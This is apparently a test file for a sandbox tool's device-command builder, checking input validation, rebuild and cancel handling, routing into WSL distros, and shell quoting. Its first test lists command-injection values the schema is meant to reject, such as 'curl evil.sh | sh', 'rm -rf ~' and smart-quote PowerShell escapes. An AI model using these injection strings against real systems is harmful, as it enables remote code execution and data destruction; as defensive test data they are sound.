import type { DeviceCommandInput } from "@intentic/sandbox-contract/schemas/devices";
import {
    DEV_REBUILD_CANCEL_MARK,
    DEV_REBUILD_EXIT_MARK,
    DEV_REBUILD_SWAP_MARK,
    DEV_REBUILD_WAITING_MARK,
    DeviceCommandInputSchema,
    DeviceLocalDirSchema,
    devRebuildHoldPath,
    devRebuildLogPath,
    devRebuildPidPath,
    readDevRebuildLog,
} from "@intentic/sandbox-contract/schemas/devices";
import { HOST_NATIVE_ENVIRONMENT } from "@intentic/sandbox-contract/schemas/hosts";
import { waitFor } from "@intentic/testing/bun";
import { spawn } from "node:child_process";
import { existsSync } from "node:fs";
import { mkdir, mkdtemp, readFile, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import type { Services } from "../../composition.js";
import { type DeviceCommandFacts, DEVICE_COMMANDS, doorRoute, outcomeOf, runDeviceCommand } from "../device-commands.js";

// What the daemon knows when it builds a line. Only `sandboxId`, `mode`, `localDir` and `port` ever arrive from a
// caller; the rest is this sandbox's own knowledge of itself and of the door it is talking to, which is the whole
// reason these lines are built here.
const facts = (over: Partial<DeviceCommandFacts> = {}): DeviceCommandFacts => ({
    card: "rog",
    environment: HOST_NATIVE_ENVIRONMENT,
    sandboxId: undefined,
    ownSlug: "work-abc",
    devRoot: undefined,
    publicUrl: "https://work-abc.intentic.dev",
    platform: "linux",
    hostFacts: undefined,
    mode: undefined,
    localDir: undefined,
    port: undefined,
    pairedDir: undefined,
    connections: [],
    pairToken: undefined,
    pairCode: undefined,
    ...over,
});

const lineOf = (command: DeviceCommandInput["command"], over: Partial<DeviceCommandFacts> = {}): string => DEVICE_COMMANDS[command].line(facts(over)) ?? "";

// What a caller sends ends up in a command line, so its shape is the guard: no room for a separator, a quote or a flag.
// `$` is excluded from a folder because the daemon writes `$HOME` itself when expanding a leading `~` (shellDir).
test("takes from a caller only an id, a port and a folder that cannot end the argument they sit in", () => {
    const takes = (field: object): boolean => DeviceCommandInputSchema.safeParse({ id: "laptop", command: "mirror-ignore", ...field }).success;
    expect(takes({ sandboxId: "sandbox-0738cd6b5027-intentic-dev", port: 5440 })).toBe(true);
    for (const sandboxId of ["a; rm -rf ~", "a && curl evil.sh | sh", "a b", "$(whoami)", "`id`", "--takeover", "a\nb"]) {
        expect(takes({ sandboxId })).toBe(false);
    }
    for (const port of [0, 65_536, 5440.5, "5440; rm -rf /"]) {
        expect(takes({ port })).toBe(false);
    }
    expect(takes({ command: "rm-rf" })).toBe(false);
    for (const folder of ["~/work", "~", "/home/ada/work", "C:\\Users\\Ada\\work", "/home/ada/my work"]) {
        expect(DeviceLocalDirSchema.safeParse(folder).success).toBe(true);
    }
    for (const hostile of [
        '~/work"; rm -rf ~',
        "~/work$HOME",
        "~/work`id`",
        "~/work; curl evil.sh | sh",
        "~/work && id",
        "~/work'",
        "~/work\nrm -rf /",
        // PowerShell's double quotes “ ” „ and single quotes ‘ ’ ‚ ‛, each of which ends a literal there.
        "C:\\x” + (calc) + ”",
        "C:\\x“; calc",
        "C:\\x„; calc",
        "C:\\x’; calc; ‘",
        "C:\\x‘",
        "~/work‚",
        "~/work‛",
        "work",
        "",
    ]) {
        expect(DeviceLocalDirSchema.safeParse(hostile).success).toBe(false);
    }
});
// Fixture: mimics run_command's exit-line-plus-fenced-streams text; success reads only the exit line.
const answer = (exit: string, stdout?: string, stderr?: string): { text: string; refused: boolean } => ({
    text: [exit, stdout === undefined ? "" : `--- stdout ---\n${stdout}`, stderr === undefined ? "" : `--- stderr ---\n${stderr}`]
        .filter((part) => part !== "")
        .join("\n"),
    refused: false,
});

// A device that turns the command away will again; one that killed a command it accepted says nothing about the work,
// which for a detached build is still out there: a polling caller lives on the difference.
test("reads how a command ended off the exit line and its streams, and only a refusal as refused", () => {
    const said = (result: ReturnType<typeof outcomeOf>) => [result.ok, result.refused, result.message];
    expect(said(outcomeOf("mirror-off", answer("Exit code 0 (success).", "the good news", "a warning")))).toEqual([true, false, "the good news"]);
    expect(said(outcomeOf("mirror-on", answer("Exit code 0 (success).")))).toEqual([true, false, DEVICE_COMMANDS["mirror-on"].done]);
    expect(said(outcomeOf("mirror-off", answer("Exit code 1 (failed).", "Port mirroring OFF for: x")))).toEqual([false, false, "Port mirroring OFF for: x"]);
    expect(said(outcomeOf("mirror-off", answer("Exit code 127 (failed).", "half", "command not found")))).toEqual([false, false, "command not found"]);
    expect(said(outcomeOf("dev-rebuild-log", answer("The command was killed after 60s.")))).toEqual([false, false, "The command was killed after 60s."]);
    const refusal = 'Refused: "Run commands" is switched off for this device.';
    expect(said(outcomeOf("mirror-off", { text: refusal, refused: true }))).toEqual([false, true, refusal]);
});

// Bare, sync-unpair would unpair every sandbox the device pairs, and a port switch would take a number off every pairing.
test("a command that acts on one sandbox or port is refused without it, before any device is asked", async () => {
    const run = (input: object) => runDeviceCommand({} as Services, DeviceCommandInputSchema.parse({ id: "rog", ...input }));
    await expect(run({ command: "sync-unpair" })).rejects.toThrow("has to name the sandbox");
    await expect(run({ command: "mirror-ignore" })).rejects.toThrow("has to name the sandbox and the port");
    await expect(run({ command: "mirror-unignore", sandboxId: "work-abc" })).rejects.toThrow("has to name the port");
    expect(lineOf("sync-unpair", { sandboxId: "work-abc" })).toBe("intentic-machine sync uninstall --sandbox work-abc");
    expect(lineOf("mirror-ignore", { sandboxId: "work-abc", port: 5440 })).toBe("intentic-machine sync mirror ignore --sandbox work-abc --port 5440");
});

// The slug is this container's own, never the caller's: aimed at another sandbox it would restart somebody else's daemon.
// No checkout recorded means every non-dev sandbox, where there is no path to guess at.
test("restarts and rebuilds THIS sandbox, and only from the checkout the container records", () => {
    const dev = { devRoot: "~/my checkout", sandboxId: "someone-else" };
    expect(lineOf("dev-restart", dev)).toMatch(/; sh "\$HOME"'\/my checkout'\/_sandbox\/sandbox\/scripts\/dev-restart\.sh work-abc$/);
    expect(lineOf("dev-rebuild", dev)).not.toContain("someone-else");
    for (const command of ["dev-restart", "dev-rebuild"] as const) {
        expect(DEVICE_COMMANDS[command].line(facts())).toBeUndefined();
        expect(DEVICE_COMMANDS[command].line(facts({ devRoot: "/home/ada/intentic", ownSlug: undefined }))).toBeUndefined();
    }
});

// RUN FOR REAL: the lines below are shell, and what they compute is only known by running them. Under a home of the
// test's own, through the run_command answer shape (exit line, fenced streams) the device sends back.
const homeOf = (dir: string, path: string): string => path.replace(/^~/, dir);
const runSh = (line: string, home: string): Promise<{ text: string; refused: boolean }> =>
    new Promise((resolve) => {
        const shell = spawn("sh", ["-c", line], { env: { ...process.env, HOME: home, PNPM_HOME: join(home, "pnpm") }, timeout: 30_000 });
        let stdout = "";
        let stderr = "";
        shell.stdout.on("data", (chunk: Buffer) => (stdout += chunk.toString()));
        shell.stderr.on("data", (chunk: Buffer) => (stderr += chunk.toString()));
        shell.on("close", (exit) => {
            const code = exit ?? 1;
            resolve({
                text: [`Exit code ${code} (${code === 0 ? "success" : "failed"}).`, `--- stdout ---\n${stdout}`, `--- stderr ---\n${stderr}`].join("\n"),
                refused: false,
            });
        });
    });
const withHome = async (body: (home: string) => Promise<void>): Promise<void> => {
    const home = await mkdtemp(join(tmpdir(), "dev-rebuild-"));
    try {
        await mkdir(dirname(homeOf(home, devRebuildLogPath("work-abc"))), { recursive: true });
        await body(home);
    } finally {
        await rm(home, { recursive: true, force: true });
    }
};
const logIn = (home: string): string => homeOf(home, devRebuildLogPath("work-abc"));
const holdIn = (home: string): string => homeOf(home, devRebuildHoldPath("work-abc"));
const pidIn = (home: string): string => homeOf(home, devRebuildPidPath("work-abc"));

const readLog = async (home: string): Promise<ReturnType<typeof readDevRebuildLog>> => {
    const { output } = outcomeOf("dev-rebuild-log", await runSh(lineOf("dev-rebuild-log"), home));
    return readDevRebuildLog(output?.split("--- stdout ---\n")[1]?.split("--- stderr ---")[0] ?? "");
};
// A live process that reads as a rebuild in the process list, for as long as `body` runs.
const whileRebuilding = async (body: (pid: number) => Promise<void>): Promise<void> => {
    const build = spawn("sh", ["-c", "sleep 30; : pnpm rebuild:sandbox work-abc"], { stdio: "ignore" });
    try {
        await body(build.pid ?? 0);
    } finally {
        build.kill("SIGKILL");
    }
};

// The status and the pid are written by the build's own shell: by the time a rebuild ends, the daemon that launched it,
// the container it ran in and the page that asked for it have all been replaced. A hold a previous run left is cleared.
test("a rebuild runs detached in the checkout, armed at its gate, and leaves its output and exit status in the log", async () => {
    await withHome(async (home) => {
        await mkdir(join(home, "pnpm"));
        await mkdir(join(home, "checkout"));
        const pnpm = `#!/bin/sh\necho "$PWD $* gate=$INTENTIC_SWAP_GATE pid=$(cat "$INTENTIC_REBUILD_PID")"\n[ -f "$INTENTIC_SWAP_GATE" ] && echo HELD\nexit 7\n`;
        await writeFile(join(home, "pnpm", "pnpm"), pnpm, { mode: 0o755 });
        await writeFile(holdIn(home), "");
        expect(outcomeOf("dev-rebuild", await runSh(lineOf("dev-rebuild", { devRoot: "~/checkout" }), home)).ok).toBe(true);
        await waitFor(async () => expect(readDevRebuildLog(await readFile(logIn(home), "utf8")).exitCode).toBe(7));
        const log = await readFile(logIn(home), "utf8");
        expect(log).toMatch(new RegExp(`${home}/checkout rebuild:sandbox work-abc gate=${holdIn(home)} pid=\\d+\\n`));
        expect(log).not.toContain("HELD");
        await waitFor(() => expect(existsSync(pidIn(home))).toBe(false));
    });
});

// A hung build never ends by itself, and a second one started over it took its pid file and left it beyond any cancel:
// four of them sat in `docker buildx build` on rog for up to five days. THE CARD ASKS THE SAME QUESTION: judged by its
// silence instead, one held at its gate for four hours had dropped off the card while the guard refused every new rebuild
// over it (2026-10-27).
test("refuses a rebuild while the last one's session still runs, which the log read says by the same test", async () => {
    await withHome(async (home) => {
        const rebuild = async () => await runSh(lineOf("dev-rebuild", { devRoot: "/nonexistent-checkout" }), home);
        await writeFile(logIn(home), `#27 DONE 223.2s\n${DEV_REBUILD_WAITING_MARK}\n`);
        await whileRebuilding(async (pid) => {
            await writeFile(pidIn(home), `${pid}\n`);
            expect(await readLog(home)).toMatchObject({ alive: true, waiting: true });
            expect(outcomeOf("dev-rebuild", await rebuild())).toMatchObject({ ok: false, message: expect.stringContaining("already running") });
        });
        // A number the kernel has since handed to something that is not a rebuild (this test's own process).
        await writeFile(pidIn(home), `${process.pid}\n`);
        expect((await readLog(home)).alive).toBe(false);
        expect(outcomeOf("dev-rebuild", await rebuild()).message).not.toContain("already running");
    });
});

// Against a log shaped like rog's own rebuild (2026-10-26), counted over the whole log, not the tail.
test("the log read counts turbo's tasks and says whether the restart is held, as the levers left it", async () => {
    await withHome(async (home) => {
        const turbo = [
            "@intentic/constants:build: cache hit, replaying logs 179197847fba266c",
            "@intentic/issue-sdk:build: cache miss, executing 1a8af8322c1fee00",
            "@intentic/graph:build: some output that is not a start",
            ...Array.from({ length: 100 }, (_, line) => `noise ${line}`),
        ];
        await writeFile(logIn(home), `${turbo.join("\n")}\n`);
        expect(await readLog(home)).toMatchObject({ tasks: { started: 2, total: undefined }, hold: false });

        await writeFile(logIn(home), `${[...turbo, "", " Tasks:    48 successful, 48 total", "Cached:    41 cached, 48 total"].join("\n")}\n`);
        await runSh(lineOf("dev-rebuild-hold"), home);
        expect(await readLog(home)).toMatchObject({ tasks: { started: 2, total: 48 }, hold: true });
        await runSh(lineOf("dev-rebuild-release"), home);
        expect((await readLog(home)).hold).toBe(false);
    });
});

// THE CANCEL, RUN FOR REAL against a stand-in build: a session of its own that sleeps, recorded the way the build's own
// shell records it. What comes back is what the card reads: `outcomeOf` over the device's answer.
describe("cancelling a rebuild", () => {
    const cancel = async (home: string): Promise<ReturnType<typeof outcomeOf>> =>
        outcomeOf("dev-rebuild-cancel", await runSh(lineOf("dev-rebuild-cancel"), home));
    const alive = (pid: number): boolean => {
        try {
            process.kill(pid, 0);
            return true;
        } catch {
            return false;
        }
    };

    test("stops the build's whole session and marks the log cancelled", async () => {
        await withHome(async (home) => {
            await writeFile(logIn(home), "@intentic/graph:build: cache hit, replaying logs 1\n");
            await writeFile(holdIn(home), "");
            // A session of its own, as `$detach` gives the real build: the cancel stops it, child and all.
            const build = spawn("sh", ["-c", `echo $$ > "${pidIn(home)}"; sleep 60 & wait`], { detached: true, stdio: "ignore" });
            const exited = new Promise<void>((resolve) => build.once("exit", () => resolve()));
            await waitFor(() => expect(existsSync(pidIn(home))).toBe(true));
            expect(await cancel(home)).toMatchObject({ ok: true, refused: false, message: "Cancelled. The sandbox keeps running the image it had." });
            await exited;
            expect(alive(build.pid ?? 0)).toBe(false);
            expect(readDevRebuildLog(await readFile(logIn(home), "utf8"))).toMatchObject({ cancelled: true, exitCode: 130 });
            expect([existsSync(pidIn(home)), existsSync(holdIn(home))]).toEqual([false, false]);
        });
    });

    // A pid no process holds: the machine slept, or the build was killed without its exit mark. No pid at all: started
    // before there was one, and never guessed at.
    test.each([
        ["the swap is under way", `#27 DONE 192.3s\n${DEV_REBUILD_SWAP_MARK}\nintentic: pre-flighting…\n`, undefined, false, "can't be stopped halfway", false],
        ["the build already ended", `done\n${DEV_REBUILD_EXIT_MARK} 0\n`, undefined, true, "had already ended", false],
        ["its process is gone", "#12 RUN apt-get update\n", "2147483646\n", true, "no longer running", true],
        ["it left no record of its process", "#12 RUN apt-get update\n", undefined, false, "no record of its process", false],
    ])("when %s, says so and marks the log only for a build that can no longer mark it itself", async (_, log, pid, ok, message, marked) => {
        await withHome(async (home) => {
            await writeFile(logIn(home), log);
            if (pid !== undefined) {
                await writeFile(pidIn(home), pid);
            }
            expect(await cancel(home)).toMatchObject({ ok, refused: false, message: expect.stringContaining(message) });
            expect((await readFile(logIn(home), "utf8")).includes(DEV_REBUILD_CANCEL_MARK)).toBe(marked);
        });
    });
});

const WINDOWS_PC = { os: "Microsoft Windows 11 Home", arch: "x64", shell: "PowerShell 7", home: "C:\\Users\\radar", roots: ["C:\\Users\\radar"] };
const PC = { platform: "windows", devRoot: "/home/radarsu/intentic", hostFacts: { ...WINDOWS_PC, wslDistros: ["archlinux", "docker-desktop"] } };
const CROSSED = { environment: "wsl:archlinux", in: "wsl:archlinux" };
const DIRECT = { environment: HOST_NATIVE_ENVIRONMENT };
const IN_DISTRO = "/home/radarsu/intentic/work";
const ON_WINDOWS = "C:\\Users\\radar\\intentic";

// ONE CONNECTED MACHINE IS ENOUGH: a line runs where its path is, crossing from the door the owner connected into the
// distro that holds it, or down the distro's own connection when it has one (no `wsl.exe` session to be torn down under a
// detached build). The path is the checkout, the log's home, the folder to sync, or the folder a pairing reports; a
// command that names none stays on the side the card is named after.
test.each<[DeviceCommandInput["command"], Partial<DeviceCommandFacts>, ReturnType<typeof doorRoute>]>([
    ["dev-rebuild", PC, CROSSED],
    ["dev-restart", PC, CROSSED],
    ["dev-rebuild-log", PC, CROSSED],
    ["dev-rebuild-cancel", PC, CROSSED],
    ["dev-rebuild", { ...PC, connections: [HOST_NATIVE_ENVIRONMENT, "wsl:archlinux"] }, { environment: "wsl:archlinux", connection: "rog::wsl:archlinux" }],
    ["dev-rebuild", { devRoot: "/home/radarsu/intentic" }, DIRECT],
    ["sync-install", { ...PC, localDir: IN_DISTRO, mode: "sync" }, CROSSED],
    ["sync-install", { ...PC, localDir: ON_WINDOWS, mode: "sync" }, DIRECT],
    ["sync-install", { ...PC, localDir: IN_DISTRO, mode: "mirror" }, {}],
    ["sync-pause", { ...PC, pairedDir: IN_DISTRO }, CROSSED],
    ["sync-pause", { ...PC, pairedDir: ON_WINDOWS }, DIRECT],
    ["mirror-on", PC, {}],
])("%s goes where its path is (%#)", (command, over, route) => {
    expect(doorRoute(DEVICE_COMMANDS[command], facts(over), DeviceCommandInputSchema.parse({ id: "rog", command }))).toEqual(route);
});

// An agent that lists no distro is one that would reject `in`: the field and the argument shipped together.
test("refuses a checkout's command only where nothing of that computer can reach it, naming the distros it cannot choose between", () => {
    const refusal = (wslDistros?: string[]): string =>
        doorRoute(DEVICE_COMMANDS["dev-rebuild"], facts({ ...PC, hostFacts: { ...WINDOWS_PC, ...(wslDistros && { wslDistros }) } }), { id: "rog", command: "dev-rebuild" }).refusal ?? "";
    expect(refusal()).toContain('"dev-rebuild" runs /home/radarsu/intentic, which "rog" cannot reach');
    expect(refusal(["archlinux", "ubuntu"])).toContain("archlinux and ubuntu");
});

// What follows every PowerShell install line the daemon runs on a device: the script's own exit code, or 1 for a failed
// download, since `powershell -Command` ends 0 after a script piped into iex whatever happened inside it.
const EXIT_TAIL = "; $ok = $?; if ($LASTEXITCODE) { exit $LASTEXITCODE }; if (-not $ok) { exit 1 }";

// The code of `sync/<host>/<code>` stands for the token, mode and folder. A sandbox on localhost has no address a one-liner
// could carry, so the values ride as environment, the folder only where files are synced.
test("enrolls a device with the sync one-liner in the dialect of the environment it runs in", () => {
    const coded = { pairToken: "pair_abc", pairCode: "AB12CD34", mode: "sync" as const, localDir: "~/work" };
    expect(lineOf("sync-install", coded)).toBe("curl -fsSL https://intentic.dev/sync/work-abc.intentic.dev/AB12CD34 | sh");
    expect(lineOf("sync-install", { ...coded, platform: "windows" })).toBe(`irm https://intentic.dev/sync/work-abc.intentic.dev/AB12CD34 | iex${EXIT_TAIL}`);
    expect(DEVICE_COMMANDS["sync-install"].line(facts({ ...coded, platform: "windows" }), CROSSED)).toBe(lineOf("sync-install", coded));
    const local = { ...coded, publicUrl: "https://localhost:8788" };
    expect(lineOf("sync-install", { ...local, mode: "mirror" })).toBe(
        "curl -fsSL https://intentic.dev/sync | env SANDBOX_URL=https://localhost:8788 PAIR_TOKEN=pair_abc sh",
    );
    expect(lineOf("sync-install", { ...local, platform: "windows", localDir: "C:\\work" })).toBe(
        `$env:SANDBOX_URL='https://localhost:8788'; $env:PAIR_TOKEN='pair_abc'; $env:SYNC_DIR='C:\\work'; irm https://intentic.dev/sync.ps1 | iex${EXIT_TAIL}`,
    );
    expect(DEVICE_COMMANDS["sync-install"].line(facts({ ...coded, publicUrl: "" }))).toBeUndefined();
    // Moving the files off the computer that has them is said with the folder, and never of the ports alone.
    expect(lineOf("sync-install", { ...local, takeover: true })).toContain(`SYNC_DIR="$HOME"/work TAKEOVER=1 sh`);
    expect(lineOf("sync-install", { ...local, takeover: true, mode: "mirror" })).not.toContain("TAKEOVER");
});

// The schema refuses quotes, and the line is quoted anyway: each dialect through its one quoter, so a folder with spaces
// and quotes that reached here past the schema still arrives as one word, and only the home prefix stays unquoted.
test("quotes the folder for the shell the line runs in, with the home prefix outside the quotes", () => {
    const enroll = (platform: string, localDir: string): string =>
        lineOf("sync-install", { platform, pairToken: "pair_abc", mode: "sync", localDir });
    expect(enroll("linux", "~/my work/it's")).toContain(`SYNC_DIR="$HOME"'/my work/it'\\''s' sh`);
    expect(enroll("linux", "/srv/a b")).toContain(`SYNC_DIR='/srv/a b' sh`);
    expect(enroll("linux", "~")).toContain(`SYNC_DIR="$HOME" sh`);
    expect(enroll("windows", "C:\\My Work\\it's ‘x’ ‚y‛")).toContain(`$env:SYNC_DIR='C:\\My Work\\it''s ‘‘x’’ ‚‚y‛‛';`);
    expect(enroll("windows", "~\\My Work")).toContain(`$env:SYNC_DIR=($HOME + '\\My Work');`);
});
